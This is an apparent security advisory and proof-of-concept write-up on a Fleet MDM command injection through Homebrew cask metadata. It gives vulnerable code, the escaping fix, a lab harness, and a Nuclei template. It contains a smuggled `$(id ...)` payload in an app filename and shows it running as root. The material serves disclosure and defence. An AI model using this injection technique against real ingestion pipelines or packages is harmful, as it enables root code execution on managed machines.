# Fleet Device Management — OS command injection via Homebrew cask metadata (GHSA-fv3p-h7wv-2jgm / CVE-2026-101045)

## At a glance

| | |
|---|---|
| Product | Fleet Device Management (Fleet MDM), `fleetdm/fleet` |
| Class | OS command injection (CWE-78, CWE-88) |
| Affected | Fleet-maintained app manifests generated before 2026-08-19; Fleet code before v4.92.0 (tested `fleet-v4.91.0`) |
| Fixed | Fleet v4.92.0 — commit `cbf639b3f345019ff8f9dfeac69713a728a5dee5` (PR #51324, 2026-08-19) |
| Severity | CVSS 3.1: 8.0 — `CVSS:3.1/AV:N/AC:H/PR:H/UI:N/S:C/C:H/I:H/A:H` |
| Credentials | None needed (attacker does not need Fleet credentials) |
| Advisory | https://github.com/fleetdm/fleet/security/advisories/GHSA-fv3p-h7wv-2jgm |

## What is Fleet-maintained apps

Fleet ships a catalogue of "Fleet-maintained apps" (FMAs): for each app, a manifest with a
version, installer URL, SHA-256, osquery queries, and generated macOS `install_script` /
`uninstall_script` that fleetd runs as root on managed hosts.

The macOS manifests are generated offline by the Homebrew ingester
(`ee/maintained-apps/ingesters/homebrew`), driven by `cmd/maintained-apps`. It reads an
input file per app plus the Homebrew cask JSON (from `formulae.brew.sh` or a local
`cask_path` file) and emits the scripts. The generated outputs are committed under
`ee/maintained-apps/outputs/` and distributed to Fleet servers as pre-built content, so a
fix to the generator takes effect for all deployments at generation time.

## Root cause

`ee/maintained-apps/ingesters/homebrew/scripts.go` interpolated cask-controlled metadata
into shell source without escaping the characters that stay special inside double quotes
(`\`, `$`, `` ` ``, `"`). The relevant sites in `fleet-v4.91.0`:

```go
// install: app artifact
appPath := appItem.String
sb.Writef(`if [ -d "$APPDIR/%[1]s" ]; then
	sudo mv "$APPDIR/%[1]s" "$TMPDIR/%[1]s.bkp" || exit $?
fi`, appPath)
sb.Writef(`if ! sudo cp -R "$TMPDIR/%[1]s" "$APPDIR"; then
	sudo rm -rf "$APPDIR/%[1]s"
	...
fi`, appPath)

// uninstall: app artifact
sb.RemoveFile(fmt.Sprintf(`"$APPDIR/%s"`, appPath))     // sudo rm -rf "$APPDIR/<appPath>"

// install: pkg artifact
sb.Writef(`sudo installer -pkg "$TMPDIR/%s" -target / || exit $?`, pkg)

// install: pkg choices in an unquoted heredoc
cat << EOF > "$CHOICE_XML"
%s
EOF

// install: binary artifact symlink
sb.Writef("mkdir -p %s", pathname)                      // unquoted
sb.Writef(`/bin/ln -h -f -s -- "%s" "%s"`, source, target)

// uninstall: script directive inside a bare single-quoted string
sb.Writef(`(cd /Users/$LOGGED_IN_USER && sudo -u "$LOGGED_IN_USER" '%s')`, u.Script.String)
```

A cask whose `artifacts[].app[]` entry is `$(id >&2; echo MARKER >&2; echo probe).app`
therefore yields, for the simplest cask (one `app` artifact, no uninstall stanza):

```bash
#!/bin/bash

# variables
APPDIR="/Applications/"

sudo rm -rf "$APPDIR/$(id >&2; echo ONEDAY_FMA_RCE_9d41c2 >&2; echo probe).app"
```

When fleetd runs that script as root, bash evaluates the command substitution before
calling `rm`: `id` and the marker echo run. The same payload also lands in the install
script at the `[ -d ]`, `mv`, `cp` and `rm` sites.

## The fix

Commit `cbf639b3f345019ff8f9dfeac69713a728a5dee5` ("Escape cask metadata in Homebrew
Fleet-maintained-app script generation", #51324) routes every cask-controlled
interpolation site through explicit escaping or an inertness check:

* `shellDoubleQuoteEscape` — backslash-escapes `\`, `$`, `` ` `` and `"` for values that
  sit inside an existing double-quoted string; values without metacharacters are
  byte-for-byte unchanged, so stored scripts for real casks do not churn.
* `escapeCaskPath` — same escaping for symlink arguments while preserving a leading
  `$APPDIR` that legitimately expands at runtime.
* `inertShellWord` — only emits the historical unquoted `mkdir -p <path>` for
  filename-safe paths; otherwise `mkdir -p -- "<escaped>"`.
* `heredocInert` — keeps the historical `cat << EOF` heredoc only when the choice XML
  has no `$`, backtick or backslash and no line equal to `EOF`; otherwise writes the XML
  with `printf '%s\n' '<single-quoted xml>'`.
* `shellSingleQuote` — used for the uninstall `script` directive instead of a bare
  `'%s'`.

With the fix the uninstall script becomes:

```bash
sudo rm -rf "$APPDIR/\$(id >&2; echo ONEDAY_FMA_RCE_9d41c2 >&2; echo probe).app"
```

so the payload is literal data and nothing executes.

The advisory states the fix is included in Fleet v4.92.0 and that remediation applied to
all deployments because manifests are generated centrally.

## Proof of concept

The vulnerability lives in the build-time ingestion pipeline, not in an HTTP endpoint of a
Fleet server, so there is no network surface on a deployed Fleet instance to scan. The
PoC therefore drives a small lab harness that compiles the real Fleet ingester from a
given release and exposes it over HTTP:

* `POST /ingest` — runs `homebrew.IngestApps` on the submitted cask (via a temporary
  `cask_path` input file) and returns the generated install/uninstall scripts;
* `POST /exploit` — ingests the cask and executes the selected generated script with
  `/bin/bash` in a temp directory (macOS-only tools such as `sudo`, `osascript`, `ditto`
  and `unzip` are stubbed), returning stdout/stderr/exit code.

`poc.py <host> <port>`:

1. POSTs this cask to `/ingest`:

   ```json
   {"cask":{"token":"fma-lab-probe","name":["FMA Lab Probe"],"version":"1.0.0",
    "url":"https://example.invalid/FMAProbe.zip","sha256":"0000…0000",
    "artifacts":[{"app":["$(id >&2; echo ONEDAY_FMA_RCE_9d41c2 >&2; echo probe).app"]}]}}
   ```

   On the vulnerable build the returned `uninstall_script` contains
   `sudo rm -rf "$APPDIR/$(id >&2; echo ONEDAY_FMA_RCE_9d41c2 >&2; echo probe).app"`;
   on the fixed build the payload is escaped with `\$(`.

2. POSTs the same cask to `/exploit` with `"script":"uninstall"`. On the vulnerable
   build the response is:

   ```json
   {"ok":true,"executed":"uninstall","exit_code":0,"stdout":"",
    "stderr":"uid=0(root) gid=0(root) groups=0(root)\nONEDAY_FMA_RCE_9d41c2\n"}
   ```

   On the fixed build `stderr` is empty.

`poc.py` exits 0 and prints `ONEDAY-PROOF: …` only when the unescaped payload is present
in the generated script **and** the injected command's output (`uid=…` and the marker)
comes back from executing it. It exits 1 when the script is escaped and nothing runs, and
2 on connection or protocol errors.

## Nuclei template

`GHSA-fv3p-h7wv-2jgm.yaml` (id `ghsa-fv3p-h7wv-2jgm`) POSTs the same cask to `{{RootURL}}/exploit`
and requires all of: HTTP 200, the marker `ONEDAY_FMA_RCE_9d41c2`, and `uid=0(root)` in
the response body. `RootURL` (rather than `BaseURL`) is used because `BaseURL` keeps the
path of the scan target, which would turn the request into `/health/exploit` whenever the
scanner is pointed at a non-root path. The response does not echo the script text, so the marker can only
come from the injected command executing. Because the flaw has no Fleet server HTTP
surface, the template targets the lab harness described above rather than a stock Fleet
deployment.

## Notes and limitations

* Landing the malicious metadata requires it to pass upstream Homebrew cask review and
  Fleet's review of the automated ingestion pull request, as the advisory notes.
* The lab executed the app-path sinks (install and uninstall). The pkg filename, choice
  XML heredoc, binary symlink and uninstall script-directive sinks are the same class and
  are covered by the fix, but were not individually executed.
* No Fleet server is involved in generating the scripts; a Fleet server only distributes
  the pre-built manifests.
